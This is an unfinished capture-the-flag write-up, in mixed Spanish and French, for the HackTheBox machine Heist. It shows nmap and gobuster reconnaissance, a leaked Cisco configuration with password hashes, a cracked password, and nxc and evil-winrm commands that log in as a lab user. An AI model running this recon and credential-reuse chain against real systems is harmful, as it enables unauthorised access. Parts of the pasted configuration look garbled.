---
hidden: true
icon: windows
---

# Heist HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/Heist?" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## Reconnaissance&#x20;

creation espace de  travail&#x20;

```bash
mkdir -p {nmap,content,script,exploit}
```

<figure><img src="../../../.gitbook/assets/image (1608).png" alt=""><figcaption></figcaption></figure>

scan nmao ports

```bash
sudo nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.96.157 -oG allPorts
```

port 443,80,135,5985,49669

<figure><img src="../../../.gitbook/assets/image (1622).png" alt=""><figcaption></figcaption></figure>

scan version de ports

```bash
sudo nmap -sCV -p80,135,445,5985,49669 10.129.96.157 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1623).png" alt=""><figcaption></figcaption></figure>

port 80&#x20;

hay un panel de login&#x20;

<figure><img src="../../../.gitbook/assets/image (1626).png" alt=""><figcaption></figcaption></figure>

vamos a hacer fuzing con archvios php

```bash
gobuster dir -w `fzf-wordlists` -u http://10.129.96.157/ -x php -t 100
```

<figure><img src="../../../.gitbook/assets/image (1629).png" alt=""><figcaption></figcaption></figure>

me encuentra archvios como issues pgp login attachment...&#x20;

si vamos a issues.php nos encontramos esto hay hazard escirbiendo un ticket a support admin que la configuracion de cisco o le va bien

y podemos merar el usausrio support admin y hazard

<figure><img src="../../../.gitbook/assets/image (1631).png" alt=""><figcaption></figcaption></figure>

aqui el contenido del atach&#x20;

```wasm
version 12.2
no service pad
service password-encryption
!
isdn switch-type basic-5ess
!
hostname ios-1
!
security passwords min-length 12
enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91
!
username rout3r password 7 0242114B0E143F015F5D1E161713
username admin privilege 15 password 7 02375012182C1A1D751618034F36415408
!
!
ip ssh authentication-retries 5
ip ssh version 2
!
!
router bgp 100
 synchronization
 bgp log-neighbor-changes
 bgp dampening
 network 192.168.0.0Â mask 300.255.255.0
 timers bgp 3 9
 redistribute connected
!
ip classless
ip route 0.0.0.0 0.0.0.0 192.168.0.1
!
!
access-list 101 permit ip any any
dialer-list 1 protocol ip list 101
!
no ip http server
no ip http secure-server
!
line vty 0 4
 session-timeout 60002375012182C1A1D751618034F36415408
 authorization exec SSH
 transport input ssh
```

aqui tenemos estas dos contrasseñañs&#x20;

```bash
$1$pdQG$o8nrSzsGXeaduXrjlvKc91
```

y esto da la contraseña : stealth1agent

<figure><img src="../../../.gitbook/assets/image (1642).png" alt=""><figcaption></figcaption></figure>

vemos que la conraseña es validad para el usuario hazard

```bash
nxc smb 10.129.96.157 -u 'hazard' -p 'stealth1agent' --shares
```

<figure><img src="../../../.gitbook/assets/image (1653).png" alt=""><figcaption></figcaption></figure>

nos conectamos con evil win rm&#x20;

```wasm
evil-winrm -u "hazard" -p "stealth1agent" -i "10.129.96.157"
```
